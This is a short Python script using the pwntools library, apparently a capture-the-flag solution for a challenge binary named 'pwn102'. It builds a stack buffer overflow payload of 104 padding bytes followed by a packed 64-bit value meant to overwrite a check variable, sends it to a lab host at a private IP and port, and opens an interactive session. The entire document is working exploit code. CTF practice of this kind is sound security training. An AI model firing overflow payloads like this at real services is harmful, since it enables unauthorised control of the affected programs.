from pwn import *

p = process('./pwn102-1644307392479.pwn102')
p = remote('10.112.180.121', 9002)


payload = b'a' * 104
payload += p64(0xC0FF330000C0D3)

p.sendline(payload)
p.interactive()

